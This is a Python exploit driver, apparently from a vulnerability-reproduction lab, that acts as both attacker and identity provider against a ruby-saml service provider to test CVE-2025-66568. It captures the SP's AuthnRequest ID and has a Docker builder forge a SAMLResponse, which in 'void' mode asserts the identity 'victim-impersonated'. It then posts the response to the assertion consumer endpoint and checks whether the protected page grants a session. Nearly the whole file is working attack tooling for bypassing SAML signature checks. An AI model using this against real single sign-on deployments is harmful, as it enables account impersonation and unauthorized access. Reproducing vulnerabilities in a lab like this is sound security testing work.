"""Self-contained attacker/victim browser for the recheck6 ruby-saml SP (CVE-2025-66568 void-canonicalization).
No live IdP: we ARE the IdP (throwaway key in ./idp). SP-initiated: GET /login, read the AuthnRequest the SP
emits (to get its ID for InResponseTo), build a SAMLResponse with the IdP key via the builder image, POST it
to /acs, read /app.
  conforming  -> MODE=genuine  (real digest, NameID=tester)
  void        -> MODE=void     (Golden void-canon Response, NameID=victim-impersonated)  [reconstruction]
Usage: driver6.py --proxy URL --sp URL --acs PATH --app PATH --login PATH --audience CID --issuer ISS
                  --builder IMG --mode conforming|void
"""
import base64, html, os, re, sys, urllib.parse, zlib, subprocess
import requests

a = sys.argv[1:]
def opt(n, d=None): return a[a.index(n) + 1] if n in a else d
s = requests.Session()
if '--proxy' in a: s.proxies = {'http': opt('--proxy')}
SP, ACS, APP, LOGIN = opt('--sp'), opt('--acs'), opt('--app'), opt('--login', '/login')
AUD, ISSUER, BUILDER, MODE = opt('--audience'), opt('--issuer'), opt('--builder'), opt('--mode')
HERE = os.path.dirname(os.path.abspath(__file__))
VICTIM = 'victim-impersonated'; USER = 'tester'

def follow(url, data=None, hops=10):
    r = None
    for _ in range(hops):
        for c in s.cookies: c.secure = False
        r = s.request('POST' if data is not None else 'GET', url, data=data, allow_redirects=False, timeout=30); data = None
        loc = r.headers.get('Location'); print(f'  {r.status_code} {urllib.parse.urlparse(url).path}')
        if not loc: return r, url
        if loc.startswith(ISSUER) or '/sso' in loc:  # the fictitious IdP: stop, we handle it ourselves
            return r, loc
        url = urllib.parse.urljoin(url, loc)
    return r, url

# 1) SP login -> capture the AuthnRequest the SP redirects with
r, loc = follow(SP + LOGIN)
reqid = ''
try:
    q = urllib.parse.parse_qs(urllib.parse.urlparse(loc).query)
    if 'SAMLRequest' in q:
        raw = zlib.decompress(base64.b64decode(q['SAMLRequest'][0]), -15).decode('utf-8', 'replace')
        mi = re.search(r'\bID="([^"]+)"', raw)
        reqid = mi.group(1) if mi else ''
except Exception as e:
    print('  (could not parse AuthnRequest ID:', e, ')')
print('  authnreq_id:', reqid or '(none)')

# 2) build the SAMLResponse with the IdP key (inside the builder image = same nokogiri as the SP)
nameid = VICTIM if MODE == 'void' else USER
bmode = 'void' if MODE == 'void' else 'genuine'
full_acs = ACS if ACS.startswith('http') else (SP + ACS)  # the SP validates Destination/Recipient against the full ACS URL
env = ['-e', f'MODE={bmode}', '-e', f'NAMEID={nameid}', '-e', f'ISSUER={ISSUER}',
       '-e', f'ACS={full_acs}', '-e', f'AUD={AUD}', '-e', f'REQID={reqid}']
IDPDIR = os.path.abspath(os.path.join(HERE, '..', '..', 'ruby', 'src', 'idp'))  # shared throwaway IdP key
cmd = ['docker', 'run', '--rm'] + env + ['-v', f'{HERE}/builder.php:/b.php:ro', '-v', f'{IDPDIR}:/idp:ro',
       BUILDER, 'php', '/b.php']
o = subprocess.run(cmd, capture_output=True, text=True, timeout=90)
if o.returncode != 0:
    print('builder failed:', o.stderr[-400:]); sys.exit(2)
saml_b64 = o.stdout.strip()

# 3) POST the Response to the ACS. Only visit the protected /app if the ACS actually granted a session
#    (302 -> Set-Cookie), as a real browser would; a rejected login (401) does not navigate on to /app.
r = s.request('POST', SP + ACS, data={'SAMLResponse': saml_b64, 'RelayState': 'rs-relay-state'},
              allow_redirects=False, timeout=30)
print(f'  {r.status_code} /acs')
if r.status_code == 302:
    o2 = requests.Session(); o2.cookies.update(s.cookies)
    if '--proxy' in a: o2.proxies = {'http': opt('--proxy')}
    for c in o2.cookies: c.secure = False
    app = o2.get(SP + APP, timeout=30)
    print('outcome:', app.status_code, APP, re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', app.text))[:160])
else:
    print('outcome: rejected', r.status_code, re.sub(r'\s+', ' ', r.text)[:140])
